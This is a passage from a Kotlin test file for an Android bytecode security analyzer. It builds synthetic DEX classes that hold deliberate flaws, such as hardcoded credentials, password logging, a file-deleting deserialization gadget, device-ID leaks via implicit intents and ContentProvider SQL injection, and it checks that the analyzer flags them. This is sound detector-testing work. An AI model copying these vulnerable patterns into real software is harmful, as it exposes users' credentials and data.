            "Lcom/test/DeleteSer;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", listOf("Ljava/io/Serializable;"), null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DeleteSer;", "readObject", listOf(ImmutableMethodParameter("Ljava/io/ObjectInputStream;", null, null)),
                    "V", AccessFlags.PRIVATE.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, readUtf),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/io/File;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 0, 0, 0, 0, fileInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, fileDelete),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 4. Serializable non-transient long ptr passed in finalize() to native freePtr(J)
        val nativeGadget = ImmutableClassDef(
            "Lcom/test/NativeGadget;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", listOf("Ljava/io/Serializable;"), null, null,
            listOf(ImmutableField("Lcom/test/NativeGadget;", "ptr", "J", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/NativeGadget;", "freePtr", listOf(ImmutableMethodParameter("J", null, null)),
                    "V", AccessFlags.PRIVATE.value or AccessFlags.NATIVE.value, null, null, null
                ),
                ImmutableMethod(
                    "Lcom/test/NativeGadget;", "finalize", emptyList(), "V", AccessFlags.PROTECTED.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_WIDE, 0, 2, ptrField),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 3, 2, 0, 1, 0, 0, freePtr),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(parcelGson, parcelSafeCl, deleteSer, nativeGadget))
        assertThat(hits.filter { it.category == "UNSAFE_DESERIALIZATION" }.map { it.sourceClass }).containsExactly(
            "Lcom/test/ParcelGson;",
            "Lcom/test/DeleteSer;",
            "Lcom/test/NativeGadget;"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects CREDENTIAL_LOG_LEAK HARDCODED_AUTH_CREDENTIALS and TAINTED_PREF_NETWORK_URL`() {
        val logD = ImmutableMethodReference("Landroid/util/Log;", "d", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "I")
        val findViewById = ImmutableMethodReference("Landroid/app/Activity;", "findViewById", listOf("I"), "Landroid/view/View;")
        val getText = ImmutableMethodReference("Landroid/widget/EditText;", "getText", emptyList(), "Landroid/text/Editable;")
        val editableToStr = ImmutableMethodReference("Landroid/text/Editable;", "toString", emptyList(), "Ljava/lang/String;")
        val mapInit = ImmutableMethodReference("Ljava/util/HashMap;", "<init>", emptyList(), "V")
        val mapPut = ImmutableMethodReference("Ljava/util/Map;", "put", listOf("Ljava/lang/Object;", "Ljava/lang/Object;"), "Ljava/lang/Object;")
        val mapGet = ImmutableMethodReference("Ljava/util/Map;", "get", listOf("Ljava/lang/Object;"), "Ljava/lang/Object;")
        val strEquals = ImmutableMethodReference("Ljava/lang/String;", "equals", listOf("Ljava/lang/Object;"), "Z")
        val getCredsRef = ImmutableMethodReference("Lcom/test/a;", "c", emptyList(), "Ljava/util/HashMap;")
        val getQueryParam = ImmutableMethodReference("Landroid/net/Uri;", "getQueryParameter", listOf("Ljava/lang/String;"), "Ljava/lang/String;")
        val putString = ImmutableMethodReference("Landroid/content/SharedPreferences\$Editor;", "putString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/SharedPreferences\$Editor;")
        val getString = ImmutableMethodReference("Landroid/content/SharedPreferences;", "getString", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Ljava/lang/String;")
        val setLoginUrlRef = ImmutableMethodReference("Lcom/test/LoginUtils;", "setLoginUrl", listOf("Ljava/lang/String;"), "V")
        val getLoginUrlRef = ImmutableMethodReference("Lcom/test/LoginUtils;", "getLoginUrl", emptyList(), "Ljava/lang/String;")
        val retrofitLoginRef = ImmutableMethodReference("Lcom/test/LoginService;", "login", listOf("Ljava/lang/String;"), "V")
        val editorField = ImmutableFieldReference("Lcom/test/LoginUtils;", "editor", "Landroid/content/SharedPreferences\$Editor;")
        val prefsField = ImmutableFieldReference("Lcom/test/LoginUtils;", "prefs", "Landroid/content/SharedPreferences;")

        val pwdViewId = 0x7f080042

        // R8-obfuscated class/method names (com.test.a.b(user, pass) -> c().get(user).equals(pass))
        val obfAuth = ImmutableClassDef(
            "Lcom/test/a;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/a;", "c", emptyList(), "Ljava/util/HashMap;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 0, ImmutableTypeReference("Ljava/util/HashMap;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 0, 0, 0, 0, 0, mapInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("admin")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("s3cr3t")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 0, 1, 2, 0, 0, mapPut),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/a;", "b",
                    listOf(
                        ImmutableMethodParameter("Ljava/lang/String;", null, null),
                        ImmutableMethodParameter("Ljava/lang/String;", null, null)
                    ),
                    "Z", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            // v2 = this, v3 = user, v4 = pass
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getCredsRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 0, 3, 0, 0, 0, mapGet),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 1, 0, 0, 0, strEquals),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT, 0),
                            ImmutableInstruction11x(Opcode.RETURN, 0)
                        ),
                        null, null
                    )
                ),
                // Logs proven password EditText (resolved via compiled layout XML resource ID 0x7f080042)
                ImmutableMethod(
                    "Lcom/test/a;", "d", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            // v3 = this
                            ImmutableInstruction31i(Opcode.CONST, 0, pwdViewId),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 0, 0, 0, 0, findViewById),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 0, 0, 0, 0, 0, getText),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 1, 0, 0, 0, 0, 0, editableToStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("AuthTag")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 1, 0, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Constant message under tag "password" must NOT be flagged
                ImmutableMethod(
                    "Lcom/test/a;", "logConstSafe", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("password")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("Password is empty")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 2, 0, 1, 0, 0, 0, logD),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val loginService = ImmutableClassDef(
            "Lcom/test/LoginService;", AccessFlags.PUBLIC.value or AccessFlags.INTERFACE.value or AccessFlags.ABSTRACT.value,
            "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/LoginService;", "login",
                    listOf(
                        ImmutableMethodParameter(
                            "Ljava/lang/String;",
                            setOf(ImmutableAnnotation(AnnotationVisibility.RUNTIME, "Lretrofit2/http/Url;", emptySet())),
                            "url"
                        )
                    ),
                    "V", AccessFlags.PUBLIC.value or AccessFlags.ABSTRACT.value, null, null, null
                )
            )
        )

        val loginUtils = ImmutableClassDef(
            "Lcom/test/LoginUtils;", AccessFlags.PUBLIC.value, "Ljava/lang/Object;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/LoginUtils;", "setLoginUrl", listOf(ImmutableMethodParameter("Ljava/lang/String;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 2, editorField),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("login_url")),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 0, 1, 3, 0, 0, putString),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/LoginUtils;", "getLoginUrl", emptyList(), "Ljava/lang/String;", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, prefsField),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 1, ImmutableStringReference("login_url")),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 3, 0, 1, 2, 0, 0, getString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction11x(Opcode.RETURN_OBJECT, 0)
                        ),
                        null, null
                    )
                )
            )
        )

        val deeplinkAct = ImmutableClassDef(
            "Lcom/test/DeeplinkAct;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/DeeplinkAct;", "handle",
                    listOf(
                        ImmutableMethodParameter("Landroid/net/Uri;", null, null),
                        ImmutableMethodParameter("Lcom/test/LoginUtils;", null, null),
                        ImmutableMethodParameter("Lcom/test/LoginService;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction21c(Opcode.CONST_STRING, 0, ImmutableStringReference("url")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 0, 0, 0, 0, getQueryParam),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 0, 0, 0, 0, setLoginUrlRef),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLoginUrlRef),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 5, 1, 0, 0, 0, retrofitLoginRef),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(
            buildDexClasses(obfAuth, loginService, loginUtils, deeplinkAct),
            passwordViewIds = setOf(pwdViewId)
        )
        assertThat(hits.map { "${it.category}:${it.sourceMethod}" }).containsExactly(
            "HARDCODED_AUTH_CREDENTIALS:b",
            "CREDENTIAL_LOG_LEAK:d",
            "TAINTED_PREF_NETWORK_URL:handle"
        )
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects SENSITIVE_DATA_IN_IMPLICIT_INTENT across direct ordered-broadcast and provider channels`() {
        val getDevId = ImmutableMethodReference("Landroid/telephony/TelephonyManager;", "getDeviceId", emptyList(), "Ljava/lang/String;")
        val setResData = ImmutableMethodReference("Landroid/content/BroadcastReceiver;", "setResultData", listOf("Ljava/lang/String;"), "V")
        val getResData = ImmutableMethodReference("Landroid/content/BroadcastReceiver;", "getResultData", emptyList(), "Ljava/lang/String;")
        val intentInitAct = ImmutableMethodReference("Landroid/content/Intent;", "<init>", listOf("Ljava/lang/String;"), "V")
        val putExtra = ImmutableMethodReference("Landroid/content/Intent;", "putExtra", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "Landroid/content/Intent;")
        val setPackage = ImmutableMethodReference("Landroid/content/Intent;", "setPackage", listOf("Ljava/lang/String;"), "Landroid/content/Intent;")
        val startAct = ImmutableMethodReference("Landroid/content/Context;", "startActivity", listOf("Landroid/content/Intent;"), "V")
        val sendBcastPerm = ImmutableMethodReference("Landroid/content/Context;", "sendBroadcast", listOf("Landroid/content/Intent;", "Ljava/lang/String;"), "V")
        val cvInit = ImmutableMethodReference("Landroid/content/ContentValues;", "<init>", emptyList(), "V")
        val cvPut = ImmutableMethodReference("Landroid/content/ContentValues;", "put", listOf("Ljava/lang/String;", "Ljava/lang/String;"), "V")
        val crInsert = ImmutableMethodReference("Landroid/content/ContentResolver;", "insert", listOf("Landroid/net/Uri;", "Landroid/content/ContentValues;"), "Landroid/net/Uri;")
        val crQuery = ImmutableMethodReference(
            "Landroid/content/ContentResolver;", "query",
            listOf("Landroid/net/Uri;", "[Ljava/lang/String;", "Ljava/lang/String;", "[Ljava/lang/String;", "Ljava/lang/String;"),
            "Landroid/database/Cursor;"
        )
        val curGetStr = ImmutableMethodReference("Landroid/database/Cursor;", "getString", listOf("I"), "Ljava/lang/String;")
        val uriParse = ImmutableMethodReference("Landroid/net/Uri;", "parse", listOf("Ljava/lang/String;"), "Landroid/net/Uri;")
        val numField = ImmutableFieldReference("Lcom/test/ProvRelay;", "num", "Ljava/lang/String;")

        // 1. Ordered broadcast channel: RcvA.setResultData(getDeviceId()) -> RcvB.getResultData() -> implicit startActivity
        val orderedRcv = ImmutableClassDef(
            "Lcom/test/OrderedRcv;", AccessFlags.PUBLIC.value, "Landroid/content/BroadcastReceiver;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/OrderedRcv;", "writeRes", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        3,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 2, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, setResData),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/OrderedRcv;", "readAndSend", listOf(ImmutableMethodParameter("Landroid/content/Context;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 3, 0, 0, 0, 0, getResData),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.example.collector")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, intentInitAct),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("k")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, putExtra),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 4, 1, 0, 0, 0, startAct),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        // 2. ContentProvider channel: insert(uri, getDeviceId) -> query(uri) -> field `num` -> implicit startActivity
        val provRelay = ImmutableClassDef(
            "Lcom/test/ProvRelay;", AccessFlags.PUBLIC.value, "Landroid/app/Activity;", null, null, null,
            listOf(ImmutableField("Lcom/test/ProvRelay;", "num", "Ljava/lang/String;", AccessFlags.PRIVATE.value, null, null, null)),
            listOf(
                ImmutableMethod(
                    "Lcom/test/ProvRelay;", "insertId",
                    listOf(
                        ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null),
                        ImmutableMethodParameter("Landroid/content/ContentResolver;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/ContentValues;")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 1, 1, 0, 0, 0, 0, cvInit),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("number")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, cvPut),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("content://com.test.p/port")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 2, 0, 0, 0, 0, uriParse),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 2),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 5, 2, 1, 0, 0, crInsert),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ProvRelay;", "queryToField", listOf(ImmutableMethodParameter("Landroid/content/ContentResolver;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        9,
                        listOf(
                            ImmutableInstruction12x(Opcode.MOVE_OBJECT, 0, 8),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 6, ImmutableStringReference("content://com.test.p/port")),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 6, 0, 0, 0, 0, uriParse),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 1),
                            ImmutableInstruction11n(Opcode.CONST_4, 2, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 3, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 4, 0),
                            ImmutableInstruction11n(Opcode.CONST_4, 5, 0),
                            ImmutableInstruction3rc(Opcode.INVOKE_VIRTUAL_RANGE, 0, 6, crQuery),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_INTERFACE, 2, 0, 2, 0, 0, 0, curGetStr),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction22c(Opcode.IPUT_OBJECT, 0, 7, numField),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/ProvRelay;", "sendField", emptyList(), "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        4,
                        listOf(
                            ImmutableInstruction22c(Opcode.IGET_OBJECT, 0, 3, numField),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.example.collector")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, intentInitAct),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("k")),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, putExtra),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 3, 1, 0, 0, 0, startAct),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                // Safe: pinned with setPackage AND permission-guarded sendBroadcast (must NOT fire)
                ImmutableMethod(
                    "Lcom/test/ProvRelay;", "sendSafe", listOf(ImmutableMethodParameter("Landroid/telephony/TelephonyManager;", null, null)),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        5,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getDevId),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Landroid/content/Intent;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("com.test.SAFE")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, intentInitAct),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 1, 2, 0, 0, 0, putExtra),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 2, 0, 0, 0, setPackage),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 3, 3, 1, 2, 0, 0, sendBcastPerm),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(
            buildDexClasses(orderedRcv, provRelay),
            receiverActionsByClass = mapOf("Lcom/test/OrderedRcv;" to setOf("com.test.ORDERED"))
        ).filter { it.category == "SENSITIVE_DATA_IN_IMPLICIT_INTENT" }
        assertThat(hits.map { "${it.sourceClass}:${it.sourceMethod}" }).containsExactly(
            "Lcom/test/OrderedRcv;:readAndSend",
            "Lcom/test/ProvRelay;:sendField"
        )

        // Action scoping: without shared broadcast action, OrderedRcv must not cross-taint
        val unscopedHits = runDeepAnalyzer(buildDexClasses(orderedRcv))
            .filter { it.category == "SENSITIVE_DATA_IN_IMPLICIT_INTENT" }
        assertThat(unscopedHits).isEmpty()
    }

    @Test
    fun `DeepBytecodeSecurityAnalyzer detects CONTENT_PROVIDER_SQL_INJECTION and kills on Long parseLong`() {
        val getLastSeg = ImmutableMethodReference("Landroid/net/Uri;", "getLastPathSegment", emptyList(), "Ljava/lang/String;")
        val sbInit = ImmutableMethodReference("Ljava/lang/StringBuilder;", "<init>", listOf("Ljava/lang/String;"), "V")
        val sbAppend = ImmutableMethodReference("Ljava/lang/StringBuilder;", "append", listOf("Ljava/lang/String;"), "Ljava/lang/StringBuilder;")
        val sbToString = ImmutableMethodReference("Ljava/lang/StringBuilder;", "toString", emptyList(), "Ljava/lang/String;")
        val appendWhere = ImmutableMethodReference("Landroid/database/sqlite/SQLiteQueryBuilder;", "appendWhere", listOf("Ljava/lang/CharSequence;"), "V")
        val parseLong = ImmutableMethodReference("Ljava/lang/Long;", "parseLong", listOf("Ljava/lang/String;"), "J")

        val prov = ImmutableClassDef(
            "Lcom/test/SqlProv;", AccessFlags.PUBLIC.value, "Landroid/content/ContentProvider;", null, null, null, null,
            listOf(
                ImmutableMethod(
                    "Lcom/test/SqlProv;", "vulnQuery",
                    listOf(
                        ImmutableMethodParameter("Landroid/net/Uri;", null, null),
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteQueryBuilder;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLastSeg),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction21c(Opcode.NEW_INSTANCE, 1, ImmutableTypeReference("Ljava/lang/StringBuilder;")),
                            ImmutableInstruction21c(Opcode.CONST_STRING, 2, ImmutableStringReference("id=")),
                            ImmutableInstruction35c(Opcode.INVOKE_DIRECT, 2, 1, 2, 0, 0, 0, sbInit),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 1, 0, 0, 0, 0, sbAppend),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 1, 0, 0, 0, 0, sbToString),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, appendWhere),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                ),
                ImmutableMethod(
                    "Lcom/test/SqlProv;", "safeQuery",
                    listOf(
                        ImmutableMethodParameter("Landroid/net/Uri;", null, null),
                        ImmutableMethodParameter("Landroid/database/sqlite/SQLiteQueryBuilder;", null, null)
                    ),
                    "V", AccessFlags.PUBLIC.value, null, null,
                    ImmutableMethodImplementation(
                        6,
                        listOf(
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 1, 4, 0, 0, 0, 0, getLastSeg),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_OBJECT, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_STATIC, 1, 0, 0, 0, 0, 0, parseLong),
                            ImmutableInstruction11x(Opcode.MOVE_RESULT_WIDE, 0),
                            ImmutableInstruction35c(Opcode.INVOKE_VIRTUAL, 2, 5, 0, 0, 0, 0, appendWhere),
                            ImmutableInstruction10x(Opcode.RETURN_VOID)
                        ),
                        null, null
                    )
                )
            )
        )

        val hits = runDeepAnalyzer(buildDexClasses(prov)).filter { it.category == "CONTENT_PROVIDER_SQL_INJECTION" }
        assertThat(hits.map { it.sourceMethod }).containsExactly("vulnQuery")
    }

    @Test
    fun `SecurityAnalyzer analyzeCrossApp links symmetric generic ACTION_SEND by custom extra and ignores standard AndroidX extras`() {
        val manifestSender = ManifestAnalysis(
            packageName = "org.cert.sendsms",
            activities = listOf(ExportedComponent("org.cert.sendsms.MainActivity", true, null, emptyList())),
            services = emptyList(), receivers = emptyList(), providers = emptyList(), customPermissions = emptyList()
        )
        val dexSender = DexAnalysis(
            packageName = "org.cert.sendsms",
            contentProviderUris = emptyList(), intentExtras = emptyList(), fileProviderPaths = emptyList(),
            rawContentUriStrings = emptyList(),
            outgoingIntents = listOf(
                OutgoingIntentInfo(
                    sourceClass = "Lorg/cert/sendsms/Button1Listener;",
                    sourceMethod = "onClick",
                    launchMethod = "startActivityForResult",
                    action = "android.intent.action.SEND",
                    extraKeys = listOf("secret", "androidx.core.app.EXTRA_CALLING_PACKAGE"),
                    mimeType = "text/plain"
                ),
                // Standard AndroidX CustomTabs extra on ACTION_VIEW must NOT link to unrelated apps
                OutgoingIntentInfo(
                    sourceClass = "Lorg/cert/sendsms/BrowserHelper;",
                    sourceMethod = "open",
                    launchMethod = "startActivity",
                    action = "android.intent.action.VIEW",
                    extraKeys = listOf("androidx.browser.customtabs.extra.SHARE_STATE", "create_new_tab")
                )
            )
        )

        val manifestEchoer = ManifestAnalysis(
            packageName = "org.cert.echoer",
            activities = listOf(
                ExportedComponent(
                    name = "org.cert.echoer.MainActivity",
                    isExported = true,
                    permission = null,
                    intentFilters = listOf(
                        IntentFilterInfo(
                            actions = listOf("android.intent.action.SEND"),
                            categories = emptyList(),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = listOf("text/plain")
                        )
                    )
                )
            ),
            services = emptyList(), receivers = emptyList(), providers = emptyList(), customPermissions = emptyList()
        )
        val dexEchoer = DexAnalysis(
            packageName = "org.cert.echoer",
            contentProviderUris = emptyList(),
            intentExtras = listOf(
                IntentInfo(
                    extraKey = "secret",
                    extraType = "String",
                    associatedAction = "android.intent.action.SEND",
                    associatedComponent = "org.cert.echoer.MainActivity",
                    sourceClass = "Lorg/cert/echoer/MainActivity;",
                    sourceMethod = "onCreate"
                )
            ),
            fileProviderPaths = emptyList(), rawContentUriStrings = emptyList()
        )

        val manifestUnrelated = ManifestAnalysis(
            packageName = "com.unrelated.mail",
            activities = listOf(
                ExportedComponent(
                    name = "com.unrelated.mail.ComposeActivity",
                    isExported = true,
                    permission = null,
                    intentFilters = listOf(
                        IntentFilterInfo(
                            actions = listOf("android.intent.action.VIEW"),
                            categories = emptyList(),
                            dataSchemes = listOf("mailto"),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = emptyList()
                        ),
                        IntentFilterInfo(
                            actions = listOf("android.intent.action.SEND"),
                            categories = emptyList(),
                            dataSchemes = emptyList(),
                            dataAuthorities = emptyList(),
                            dataPaths = emptyList(),
                            mimeTypes = listOf("image/*")
                        )
                    )
                )
            ),
            services = emptyList(), receivers = emptyList(), providers = emptyList(), customPermissions = emptyList()
        )
        val dexUnrelated = DexAnalysis(
            packageName = "com.unrelated.mail",
            contentProviderUris = emptyList(),
